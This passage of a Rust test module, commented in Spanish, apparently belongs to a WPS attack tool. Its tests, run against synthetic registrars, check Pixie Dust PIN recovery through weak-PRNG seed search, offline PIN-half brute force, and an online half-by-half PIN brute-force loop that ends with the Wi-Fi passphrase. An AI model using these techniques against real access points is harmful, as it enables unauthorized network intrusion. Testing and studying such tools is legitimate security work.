        let m2 = r.build_m2(&m1).expect("M2 registrador");
        e.process_m2(&m2, &m1, &wrong).expect("M2 enrollee");
        let m3 = e.build_m3(&m2, [0x66; 16], [0x77; 16]).expect("M3 enrollee");
        r.process_m3(&m3, &m2).expect("M3 registrador");
        let m4 = r.build_m4(&m3, [0x67; 16], [0x78; 16], &[0x55; 16]).expect("M4 registrador");
        assert_eq!(e.process_m4(&m4, &m3).unwrap_err(), WpsError::FirstHalfMismatch);
        let p1 = e.brute_first_half(&m4, &m3).expect("P1 offline desde R-Hash1");
        assert_eq!(p1, 1234);
        let m5 = e.build_m5(&m4, &[0x88; 16]).expect("M5 enrollee");
        r.process_m5(&m5, &m4).expect("M5 registrador");
        let m6 = r.build_m6(&m5, [0x78; 16], &[0x66; 16]).expect("M6 registrador");
        assert_eq!(e.process_m6(&m6, &m5).unwrap_err(), WpsError::SecondHalfMismatch);
        let p2 = e.brute_second_half(&m6, &m5).expect("P2 offline desde R-Hash2");
        assert_eq!(&p2, b"5670");
        let m7 = e.build_m7(&m6, &[0x99; 16]).expect("M7 enrollee");
        r.process_m7(&m7, &m6).expect("M7 registrador");
        let mut cred = Vec::new();
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_INDEX, &[1]));
        cred.extend_from_slice(&wps_attr(TAG_SSID, b"La Fory 3H"));
        cred.extend_from_slice(&wps_attr(TAG_AUTH_TYPE, &0x0020u16.to_be_bytes()));
        cred.extend_from_slice(&wps_attr(TAG_ENCR_TYPE, &0x0008u16.to_be_bytes()));
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY_INDEX, &[1]));
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY, b"test-pass-123"));
        cred.extend_from_slice(&wps_attr(TAG_MAC_ADDR, &r.mac_r));
        let m8 = r.build_m8(&m7, &cred, &[0xAA; 16]).expect("M8 registrador");
        let got = e.process_m8(&m8, &m7).expect("M8 enrollee");
        assert_eq!(got.psk, b"test-pass-123");
    }

    #[test]
    fn pixie_rejects_wrong_hashes() {
        let (session, reg, mut e1, e2, authkey, es1, es2) = pixie_fixture(*b"12345670");
        e1[0] ^= 1;
        assert!(pixie_recover_pin(&authkey, &session.pub_e, &reg.pub_r, &e1, &e2, &es1, &es2).is_none());
    }

    #[test]
    fn pixie_seed_search_recovers_pin_from_weak_prng() {
        // AP ficticio cuyo PRNG (modelo documentado) genera su privada DH y
        // E-S1/E-S2 de un mismo flujo con semilla conocida.
        let seed = 0x1234u64;
        let model = PixiePrng::Sha256Ctr;
        let stream = pixie_prng_stream(model, seed);
        let q = dh_order();
        let priv_e = BigUint::from_bytes_be(&stream[..32]) % &q;
        let pke = dh_pubkey(&priv_e);
        let es1: [u8; 16] = stream[32..48].try_into().unwrap();
        let es2: [u8; 16] = stream[48..64].try_into().unwrap();
        // Registrador (nosotros) con su privada conocida.
        let priv_r = BigUint::from(0x0BADF00Du32);
        let pkr = dh_pubkey(&priv_r);
        let nonce_e = [0x11u8; 16];
        let nonce_r = [0x22u8; 16];
        let mac_e = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let shared = dh_shared(&pke, &priv_r);
        let keys = derive_keys_from_shared(&shared, &nonce_e, &mac_e, &nonce_r);
        let pin = *b"12345670";
        let (psk1, psk2) = derive_psk_halves(&keys.authkey, &pin);
        let e_hash1 = hmac_sha256(&keys.authkey, &[&es1, &psk1, &pke, &pkr]);
        let e_hash2 = hmac_sha256(&keys.authkey, &[&es2, &psk2, &pke, &pkr]);

        let hit = pixie_recover_from_seeds(
            &pke, &pkr, &priv_r, &nonce_e, &mac_e, &nonce_r, &e_hash1, &e_hash2,
            seed - 3, 7, model,
        )
        .expect("la semilla está en el rango");
        assert_eq!(hit.seed, seed);
        assert_eq!(hit.pin, pin);

        // Fuera de rango -> nada.
        assert!(pixie_recover_from_seeds(
            &pke, &pkr, &priv_r, &nonce_e, &mac_e, &nonce_r, &e_hash1, &e_hash2,
            seed + 100, 5, model,
        )
        .is_none());
        // Otro modelo -> nada (no coincide el flujo).
        assert!(pixie_recover_from_seeds(
            &pke, &pkr, &priv_r, &nonce_e, &mac_e, &nonce_r, &e_hash1, &e_hash2,
            seed - 3, 7, PixiePrng::Mt19937,
        )
        .is_none());
    }

    #[test]
    fn pixie_seed_search_mt19937_model() {
        let seed = 7u64;
        let model = PixiePrng::Mt19937;
        let stream = pixie_prng_stream(model, seed);
        let q = dh_order();
        let priv_e = BigUint::from_bytes_be(&stream[..32]) % &q;
        let pke = dh_pubkey(&priv_e);
        let es1: [u8; 16] = stream[32..48].try_into().unwrap();
        let es2: [u8; 16] = stream[48..64].try_into().unwrap();
        let priv_r = BigUint::from(424243u32);
        let pkr = dh_pubkey(&priv_r);
        let nonce_e = [0x11u8; 16];
        let nonce_r = [0x22u8; 16];
        let mac_e = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let shared = dh_shared(&pke, &priv_r);
        let keys = derive_keys_from_shared(&shared, &nonce_e, &mac_e, &nonce_r);
        let pin = *b"00005678";
        let (psk1, psk2) = derive_psk_halves(&keys.authkey, &pin);
        let e_hash1 = hmac_sha256(&keys.authkey, &[&es1, &psk1, &pke, &pkr]);
        let e_hash2 = hmac_sha256(&keys.authkey, &[&es2, &psk2, &pke, &pkr]);

        let hit = pixie_recover_from_seeds(
            &pke, &pkr, &priv_r, &nonce_e, &mac_e, &nonce_r, &e_hash1, &e_hash2,
            0, 20, model,
        )
        .expect("MT19937 con semilla 7 en el rango");
        assert_eq!(hit.seed, seed);
        assert_eq!(hit.pin, pin);
    }

    #[test]
    fn registrar_seed_search_recovers_unknown_pin() {
        // Pixie completo en la sesión registrador: el AP (enrollee) usa un PRNG
        // débil; con M1+M3 se recupera la semilla, el PIN y se sigue M4-M7.
        let model = PixiePrng::Sha256Ctr;
        let seed = 0x00C0FFEEu64;
        let stream = pixie_prng_stream(model, seed);
        let q = dh_order();
        let priv_e = BigUint::from_bytes_be(&stream[..32]) % &q;
        let es1: [u8; 16] = stream[32..48].try_into().unwrap();
        let es2: [u8; 16] = stream[48..64].try_into().unwrap();
        let pin = *b"12345670";
        let mut e = EnrolleeSession::new(
            [0x02, 0x11, 0x22, 0x33, 0x44, 0x55],
            [0xAA; 16],
            [0x11; 16],
            priv_e,
        );
        // Registrador en modo Pixie: PIN desconocido (placeholder).
        let mut r = RegistrarSession::new(
            [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            [0xBB; 16],
            [0x22; 16],
            BigUint::from(987654u32),
            b"00000000",
        );
        let m1 = e.build_m1();
        r.process_m1(&m1).expect("M1 registrador");
        let m2 = r.build_m2(&m1).expect("M2 registrador");
        e.process_m2(&m2, &m1, &pin).expect("M2 enrollee");
        let m3 = e.build_m3(&m2, es1, es2).expect("M3 enrollee");
        r.process_m3(&m3, &m2).expect("M3 registrador");

        let hit = r
            .pixie_recover_pin_from_seeds(seed - 2, 5, model)
            .expect("la semilla está en el rango");
        assert_eq!(hit.seed, seed);
        assert_eq!(hit.pin, pin);
        r.set_pin(hit.pin);

        // Con el PIN recuperado el intercambio continúa hasta M7.
        let m4 = r.build_m4(&m3, [0x33; 16], [0x44; 16], &[0x55; 16]).expect("M4");
        e.process_m4(&m4, &m3).expect("M4 enrollee");
        let m5 = e.build_m5(&m4, &[0x88; 16]).expect("M5 enrollee");
        r.process_m5(&m5, &m4).expect("M5 registrador");
        let m6 = r.build_m6(&m5, [0x44; 16], &[0x66; 16]).expect("M6");
        e.process_m6(&m6, &m5).expect("M6 enrollee");
        let m7 = e.build_m7(&m6, &[0x99; 16]).expect("M7 enrollee");
        r.process_m7(&m7, &m6).expect("M7 registrador");
    }

    fn pixie_fixture(
        pin: [u8; 8],
    ) -> (
        EnrolleeSession,
        FakeRegistrar,
        [u8; 32],
        [u8; 32],
        [u8; 32],
        [u8; 16],
        [u8; 16],
    ) {
        let mac_e = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let mut session = EnrolleeSession::new(mac_e, [0xAA; 16], [0x11; 16], BigUint::from(424243u32));
        let reg = FakeRegistrar {
            mac_r: [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            nonce_r: [0x22; 16],
            uuid_r: [0xBB; 16],
            privk_r: BigUint::from(987654u32),
            pub_r: dh_pubkey(&BigUint::from(987654u32)),
            pin,
            rs1: [0x33; 16],
            rs2: [0x44; 16],
            iv: [0x55; 16],
        };
        let m1 = session.build_m1();
        let m2 = reg.build_m2(&session, &m1);
        session.process_m2(&m2, &m1, &pin).unwrap();
        let m3 = session.build_m3(&m2, [0x66; 16], [0x77; 16]).unwrap();
        let m4 = reg.build_m4(&session, &m3);
        session.process_m4(&m4, &m3).unwrap();
        let m5 = session.build_m5(&m4, &[0x88; 16]).unwrap();
        let m6 = reg.build_m6(&session, &m5);
        session.process_m6(&m6, &m5).unwrap();
        let m7 = session.build_m7(&m6, &[0x99; 16]).unwrap();
        let _m8 = reg.build_m8(&session, &m7);
        let t3 = wps_parse_tlvs(&m3);
        let e1: [u8; 32] = wps_attr_get(&t3, TAG_E_HASH1).unwrap().try_into().unwrap();
        let e2: [u8; 32] = wps_attr_get(&t3, TAG_E_HASH2).unwrap().try_into().unwrap();
        let authkey = session.keys.as_ref().unwrap().authkey;
        let es1 = session.es1();
        let es2 = session.es2();
        (session, reg, e1, e2, authkey, es1, es2)
    }

    #[test]
    fn wrong_first_half_fails_at_m4() {
        // PIN con primera mitad distinta (checksum también distinto).
        let r = run_flow(b"99999990");
        assert_eq!(r.unwrap_err(), WpsError::FirstHalfMismatch);
    }

    #[test]
    fn wrong_second_half_fails_at_m6() {
        // Misma 1ª mitad (1234), segunda mitad errónea pero checksum válido:
        // 1234 + "999" + checksum -> construir PIN válido con 2ª mitad 999x.
        let c = wps_pin_checksum(1234999);
        let pin2 = format!("1234999{c}");
        let pin2b = pin2.as_bytes();
        let mut pin_arr = [0u8; 8];
        pin_arr.copy_from_slice(pin2b);
        let r = run_flow(&pin_arr);
        assert_eq!(r.unwrap_err(), WpsError::SecondHalfMismatch);
    }

    #[test]
    fn msg_type_values_are_on_wire() {
        // Regresión cont.113: M1=0x04... (el prototipo usaba 1,2,3,4).
        let s = EnrolleeSession::new([2, 1, 2, 3, 4, 5], [0; 16], [1; 16], BigUint::from(7u32));
        let m1 = s.build_m1();
        let tlvs = wps_parse_tlvs(&m1);
        assert_eq!(wps_attr_get(&tlvs, TAG_MSG_TYPE), Some(&[MSG_M1][..]));
        assert_eq!(wps_attr_get(&tlvs, TAG_VERSION), Some(&[0x10u8][..]));
    }

    #[test]
    fn m1_primary_dev_type_y_os_version_validos() {
        // Regresion cont.244: PrimaryDevType tenia OUI 00:50:F2:00 (en vez de
        // 04) y subcategoria 0x0100; OSVersion sin bit 0x80. Ambos APs
        // propios respondian M2D con config_error=0.
        let s = EnrolleeSession::new([2, 1, 2, 3, 4, 5], [0; 16], [1; 16], BigUint::from(7u32));
        let m1 = s.build_m1();
        let tlvs = wps_parse_tlvs(&m1);
        assert_eq!(
            wps_attr_get(&tlvs, 0x1054),
            Some(&[0x00, 0x01, 0x00, 0x50, 0xF2, 0x04, 0x00, 0x01][..])
        );
        let os = wps_attr_get(&tlvs, 0x102D).unwrap();
        assert_eq!(os.len(), 4);
        assert_ne!(os[0] & 0x80, 0, "OSVersion debe llevar el bit 0x80");
    }

    #[test]
    fn wps_pin_from_halves_has_valid_checksum() {
        assert_eq!(&wps_pin_from_halves(1234, 567).unwrap(), b"12345670");
        assert_eq!(&wps_pin_from_halves(0, 0).unwrap(), b"00000000");
        assert!(wps_pin_from_halves(10000, 0).is_none());
        assert!(wps_pin_from_halves(0, 1000).is_none());
        // El checksum del útil de 8 dígitos coincide con el calculado aparte.
        let pin = wps_pin_from_halves(4242, 987).unwrap();
        let v7: u32 = std::str::from_utf8(&pin[..7]).unwrap().parse().unwrap();
        assert_eq!(pin[7] - b'0', wps_pin_checksum(v7) as u8);
    }

    #[test]
    fn pin_scheduler_walks_halves_and_stops() {
        let mut s = PinScheduler::new();
        assert_eq!(s.current(), wps_pin_from_halves(0, 0));
        assert_eq!(s.attempts(), 0);

        // Primera P1 rechazada en M4: sube P1 y mantiene P2=000.
        s.on_pin_step(PinStep::FirstHalfRejected);
        assert_eq!(s.current(), wps_pin_from_halves(1, 0));
        assert_eq!(s.attempts(), 1);
        assert!(!s.first_half_ok());

        // M4 acepta P1=1; M6 rechaza P2=000 -> siguiente es 001 misma P1.
        s.on_pin_step(PinStep::FirstHalfAccepted);
        assert!(s.first_half_ok());
        assert_eq!(s.current(), wps_pin_from_halves(1, 0));
        s.on_pin_step(PinStep::SecondHalfRejected);
        assert_eq!(s.current(), wps_pin_from_halves(1, 1));
        assert_eq!(s.attempts(), 2);

        // Recorriendo hasta P2=999: al rechazar 999 pasa a P1=2, P2=000.
        for _ in 0..998 {
            s.on_pin_step(PinStep::SecondHalfRejected);
        }
        assert_eq!(s.current(), wps_pin_from_halves(1, 999));
        s.on_pin_step(PinStep::SecondHalfRejected);
        assert_eq!(s.current(), wps_pin_from_halves(2, 0));
        assert!(!s.first_half_ok());

        // Credential termina y no ofrece más candidatos.
        s.on_pin_step(PinStep::Credential);
        assert!(s.is_finished());
        assert!(s.current().is_none());
    }

    #[test]
    fn pin_scheduler_exhausts_at_last_half() {
        let mut s = PinScheduler::new();
        // Agotar P1=0000..9998 con rechazo de primera mitad.
        for _ in 0..9999 {
            s.on_pin_step(PinStep::FirstHalfRejected);
        }
        assert_eq!(s.current(), wps_pin_from_halves(9999, 0));
        assert!(!s.is_finished());
        s.on_pin_step(PinStep::FirstHalfRejected);
        assert!(s.is_finished());
        assert!(s.current().is_none());
        assert_eq!(s.attempts(), 10000);
    }

    fn registrar_with_pin(pin: [u8; 8]) -> FakeRegistrar {
        FakeRegistrar {
            mac_r: [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            nonce_r: [0x22; 16],
            uuid_r: [0xBB; 16],
            privk_r: BigUint::from(987654u32),
            pub_r: dh_pubkey(&BigUint::from(987654u32)),
            pin,
            rs1: [0x33; 16],
            rs2: [0x44; 16],
            iv: [0x55; 16],
        }
    }

    /// Un intento completo M1–M8 contra un registrador sintético que RECHAZA
    /// mitades erróneas con ConfigError=18 (como el AP real).
    fn attempt_against(reg: &FakeRegistrar, guess: &[u8; 8]) -> PinAttemptOutcome {
        let mut session = EnrolleeSession::new(
            [0x02, 0x11, 0x22, 0x33, 0x44, 0x55],
            [0xAA; 16],
            [0x11; 16],
            BigUint::from(424243u32),
        );
        let m1 = session.build_m1();
        let m2 = reg.build_m2(&session, &m1);
        if let Err(e) = session.process_m2(&m2, &m1, guess) {
            return PinAttemptOutcome::Inconclusive(format!("m2: {e}"));
        }
        let Ok(m3) = session.build_m3(&m2, [0x66; 16], [0x77; 16]) else {
            return PinAttemptOutcome::Inconclusive("m3".into());
        };
        let keys = reg.keys_for(&session);
        if !reg.verify_e_hash(&session, &m3, &session.es1(), true) {
            // M4 de rechazo con ConfigError=18 (mitad 1 incorrecta).
            let mut m4 = Vec::new();
            m4.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m4.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M4]));
            m4.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &session.nonce_e));
            m4.extend_from_slice(&wps_attr(TAG_CONFIG_ERROR, &CFG_DEV_PWD_AUTH_FAILURE.to_be_bytes()));
            append_authenticator(&keys.authkey, &m3, &mut m4);
            return match session.process_m4(&m4, &m3) {
                Err(WpsError::FirstHalfRejected(c)) => PinAttemptOutcome::FirstHalfRejected(c),
                other => PinAttemptOutcome::Inconclusive(format!("m4 rechazo inesperado: {other:?}")),
            };
        }
        let m4 = reg.build_m4(&session, &m3);
        if let Err(e) = session.process_m4(&m4, &m3) {
            return match e {
                WpsError::FirstHalfRejected(c) => PinAttemptOutcome::FirstHalfRejected(c),
                other => PinAttemptOutcome::Inconclusive(format!("m4: {other}")),
            };
        }
        let Ok(m5) = session.build_m5(&m4, &[0x88; 16]) else {
            return PinAttemptOutcome::Inconclusive("m5".into());
        };
        if !reg.verify_e_hash(&session, &m3, &session.es2(), false) {
            // M6 de rechazo con ConfigError=18 (mitad 2 incorrecta, misma P1).
            let mut m6 = Vec::new();
            m6.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m6.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M6]));
            m6.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &session.nonce_e));
            m6.extend_from_slice(&wps_attr(TAG_CONFIG_ERROR, &CFG_DEV_PWD_AUTH_FAILURE.to_be_bytes()));
            append_authenticator(&keys.authkey, &m5, &mut m6);
            return match session.process_m6(&m6, &m5) {
                Err(WpsError::SecondHalfMismatch) | Err(WpsError::Config(CFG_DEV_PWD_AUTH_FAILURE)) => {
                    PinAttemptOutcome::SecondHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
                }
                other => PinAttemptOutcome::Inconclusive(format!("m6 rechazo inesperado: {other:?}")),
            };
        }
        let m6 = reg.build_m6(&session, &m5);
        if let Err(e) = session.process_m6(&m6, &m5) {
            return match e {
                WpsError::SecondHalfMismatch | WpsError::Config(CFG_DEV_PWD_AUTH_FAILURE) => {
                    PinAttemptOutcome::SecondHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
                }
                WpsError::Config(c) if c == CFG_SETUP_LOCKED => PinAttemptOutcome::Locked(c),
                other => PinAttemptOutcome::Inconclusive(format!("m6: {other}")),
            };
        }
        let Ok(m7) = session.build_m7(&m6, &[0x99; 16]) else {
            return PinAttemptOutcome::Inconclusive("m7".into());
        };
        let m8 = reg.build_m8(&session, &m7);
        match session.process_m8(&m8, &m7) {
            Ok(cred) => PinAttemptOutcome::Credential(cred),
            Err(e) => PinAttemptOutcome::Inconclusive(format!("m8: {e}")),
        }
    }

    #[test]
    fn pin_loop_finds_target_by_halves_without_tables() {
        // Objetivo con P1=0042 y P2=007: el bucle debe recorrer P1 0000..0041
        // (42 intentos) y luego P2 000..006 con P1=0042 (7 intentos); el
        // intento 50 (1-based) acierta. Nada de 10^8: solo se prueba la mitad
        // necesaria en cada fase.
        let target = wps_pin_from_halves(42, 7).unwrap();
        let reg = registrar_with_pin(target);
        let mut sched = PinScheduler::new();
        let stop = PinScheduler::run_pin_loop(&mut sched, 0, |guess| attempt_against(&reg, guess));
        match stop {
            PinLoopStop::Credential { attempts, credential } => {
                assert_eq!(attempts, 50);
                assert_eq!(credential.psk, b"test-pass-123");
                assert_eq!(credential.ssid, "La Fory 3H");
            }
            other => panic!("se esperaba credencial; salió {other:?}"),
        }
        assert!(sched.is_finished());

        // Reanudar desde P1=0042,P2=000 no repite los 42 P1 anteriores.
        let reg2 = registrar_with_pin(target);
        let mut sched2 = PinScheduler::starting_at(42, 0);
        let stop2 = PinScheduler::run_pin_loop(&mut sched2, 0, |guess| attempt_against(&reg2, guess));
        match stop2 {
            PinLoopStop::Credential { attempts, .. } => assert_eq!(attempts, 8),
            other => panic!("reanudación inesperada: {other:?}"),
        }
    }

    #[test]
    fn pin_loop_stops_on_lockout_max_and_inconclusive() {
        let mut sched = PinScheduler::new();
        let mut calls = 0u64;
        let stop = PinScheduler::run_pin_loop(&mut sched, 0, |_| {
            calls += 1;
            if calls == 3 {
                PinAttemptOutcome::Locked(CFG_SETUP_LOCKED)
            } else {
                PinAttemptOutcome::FirstHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
            }
        });
        assert_eq!(stop, PinLoopStop::Locked { attempts: 3, cfg_error: 15 });
        assert_eq!(calls, 3);

        // Tope de intentos: 5 rechazos y parar; no avanza más.
        let mut sched = PinScheduler::new();
        let mut calls = 0u64;
        let stop = PinScheduler::run_pin_loop(&mut sched, 5, |_| {
            calls += 1;
            PinAttemptOutcome::FirstHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
        });
        assert_eq!(stop, PinLoopStop::MaxAttempts { attempts: 5 });
        assert_eq!(calls, 5);

        // Inconcluso (timeout/transporte): NO se trata como PIN incorrecto;
        // no consume la P1 y devuelve el motivo.
        let mut sched = PinScheduler::new();
        let before = sched.current().unwrap();
        let stop = PinScheduler::run_pin_loop(&mut sched, 0, |_| {
            PinAttemptOutcome::Inconclusive("timeout m4".into())
        });
        assert_eq!(stop, PinLoopStop::Aborted { attempts: 1, reason: "timeout m4".into() });
        assert_eq!(sched.current().unwrap(), before);

        // Punto inicial fuera de rango: termina sin probar nada.
        let mut sched = PinScheduler::starting_at(10000, 0);
        let stop = PinScheduler::run_pin_loop(&mut sched, 0, |_| panic!("no debe probar"));
        assert_eq!(stop, PinLoopStop::Exhausted { attempts: 0 });

        // Cancelación: parada limpia sin marcar el PIN como rechazado.
        let mut sched = PinScheduler::starting_at(7, 3);
        let stop = PinScheduler::run_pin_loop(&mut sched, 100, |_| PinAttemptOutcome::Cancelled);
        assert_eq!(stop, PinLoopStop::Cancelled { attempts: 1 });
        assert_eq!(sched.current().unwrap(), wps_pin_from_halves(7, 3).unwrap());
    }

    #[test]
    fn pin_confirmed_stops_loop_and_reports_pin() {
        let target = wps_pin_from_halves(0, 5).unwrap();
        let mut sched = PinScheduler::new();
        let stop = PinScheduler::run_pin_loop(&mut sched, 100, |guess| {
            let p1: u16 = (0..4).fold(0u16, |a, i| a * 10 + (guess[i] - b'0') as u16);
            let p2: u16 = (0..3).fold(0u16, |a, i| a * 10 + (guess[4 + i] - b'0') as u16);
            if p1 != 0 {
                PinAttemptOutcome::FirstHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
            } else if p2 != 5 {
                PinAttemptOutcome::SecondHalfRejected(CFG_DEV_PWD_AUTH_FAILURE)
            } else {
                PinAttemptOutcome::PinConfirmed(*guess)
            }
        });
        assert_eq!(stop, PinLoopStop::PinConfirmed { attempts: 6, pin: target });
    }
}
